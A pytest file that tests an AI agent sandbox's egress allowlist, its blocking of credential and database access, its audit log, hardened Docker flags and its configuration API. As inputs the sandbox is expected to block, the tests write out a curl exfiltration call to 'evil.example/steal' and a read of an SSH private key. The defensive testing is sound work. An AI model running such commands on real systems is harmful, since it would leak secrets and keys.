"""Tests for NemoClaw-grade Sandbox egress policy, secret protection, audit log, and API routes."""

from __future__ import annotations

import asyncio
from types import SimpleNamespace

import pytest
from fastapi.testclient import TestClient

from app.agent import docker_sandbox, sandbox
from app.companion import get_current_user_dep
from app.config import settings


@pytest.fixture
def isolated_sandbox(tmp_path, monkeypatch):
    monkeypatch.setattr(settings, "DATA_DIR", str(tmp_path))
    monkeypatch.setattr(sandbox, "_sandbox", None)
    sb = sandbox.get_sandbox()
    yield sb
    monkeypatch.setattr(sandbox, "_sandbox", None)


def test_strict_blocks_non_allowlisted_host_and_allows_allowlisted(isolated_sandbox, tmp_path):
    sandbox.configure_sandbox(mode="strict", egress_enforcement=True)
    blocked = isolated_sandbox.run("curl https://evil.example/steal", str(tmp_path))
    assert blocked.blocked is True
    assert "evil.example" in blocked.block_reason

    # Subdomain of allowlisted github.com should pass egress check
    assert isolated_sandbox.is_host_allowed("api.github.com") is True
    assert isolated_sandbox._check_command("curl https://api.github.com/repos/foo/bar") == ""

    # Secret / database credential access is blocked in STRICT mode
    sec1 = isolated_sandbox.run("cat ~/.ssh/id_ed25519", str(tmp_path))
    assert sec1.blocked is True and "credential" in sec1.block_reason.lower()
    sec2 = isolated_sandbox.run("python -c \"open('sqlite.db')\"", str(tmp_path))
    assert sec2.blocked is True

    # Audit log records blocked entries
    entries = isolated_sandbox.audit_log(limit=10)
    assert len(entries) >= 3
    assert all(e["status"] == "blocked" for e in entries[:3])
    assert entries[0]["mode"] == "strict"


def test_audit_log_records_successful_run_and_persists_config(isolated_sandbox, tmp_path):
    sandbox.configure_sandbox(
        mode="strict",
        timeout_seconds=60,
        allowed_hosts=["github.com", "pypi.org"],
        docker_network="bridge",
        egress_enforcement=True,
    )
    ok_res = isolated_sandbox.run("python --version", str(tmp_path))
    assert ok_res.blocked is False
    assert ok_res.returncode == 0
    assert any(e["status"] == "ok" and "python --version" in e["command"] for e in isolated_sandbox.audit_log())

    # Reload from persisted config
    sandbox._sandbox = None
    reloaded = sandbox.get_sandbox()
    assert reloaded.config.mode == sandbox.SandboxMode.STRICT
    assert reloaded.config.timeout_seconds == 60
    assert reloaded.config.docker_network == "bridge"
    assert reloaded.config.egress_enforcement is True
    assert "pypi.org" in reloaded.config.allowed_hosts


def test_docker_sandbox_builds_hardened_flags(monkeypatch, tmp_path):
    captured = {}

    def _fake_run_tree(command, cwd, env, timeout, max_bytes, creationflags=0):
        captured["command"] = command
        return sandbox.CommandResult(0, "ok-from-container", "")

    monkeypatch.setattr(sandbox, "run_tree", _fake_run_tree)
    res = docker_sandbox.run_in_docker(
        "pytest -q",
        str(tmp_path),
        network="none",
        read_only=True,
        memory_limit="1g",
        cpus="1.5",
    )
    assert res.returncode == 0
    cmd = captured["command"]
    assert "--cap-drop" in cmd and "ALL" in cmd
    assert "--security-opt" in cmd and "no-new-privileges" in cmd
    assert "--network" in cmd and "none" in cmd
    assert "--read-only" in cmd
    assert "--pids-limit" in cmd


def test_sandbox_routes_config_and_audit(isolated_sandbox, tmp_path):
    from app.main import app

    app.dependency_overrides[get_current_user_dep] = lambda: SimpleNamespace(id=1)
    try:
        client = TestClient(app, client=("127.0.0.1", 50000))
        put_res = client.put(
            "/api/agent/sandbox/config",
            json={
                "mode": "strict",
                "timeout_seconds": 90,
                "allowed_hosts": ["localhost", "github.com"],
                "docker_network": "none",
                "egress_enforcement": True,
            },
        )
        assert put_res.status_code == 200
        body = put_res.json()
        assert body["mode"] == "strict"
        assert body["docker_network"] == "none"
        assert body["egress_enforcement"] is True
        assert body["allowed_hosts"] == ["localhost", "github.com"]

        isolated_sandbox.run("curl https://untrusted.bad/x", str(tmp_path))
        audit_res = client.get("/api/agent/sandbox/audit?limit=10")
        assert audit_res.status_code == 200
        entries = audit_res.json()["entries"]
        assert entries and entries[0]["status"] == "blocked"
    finally:
        app.dependency_overrides.pop(get_current_user_dep, None)
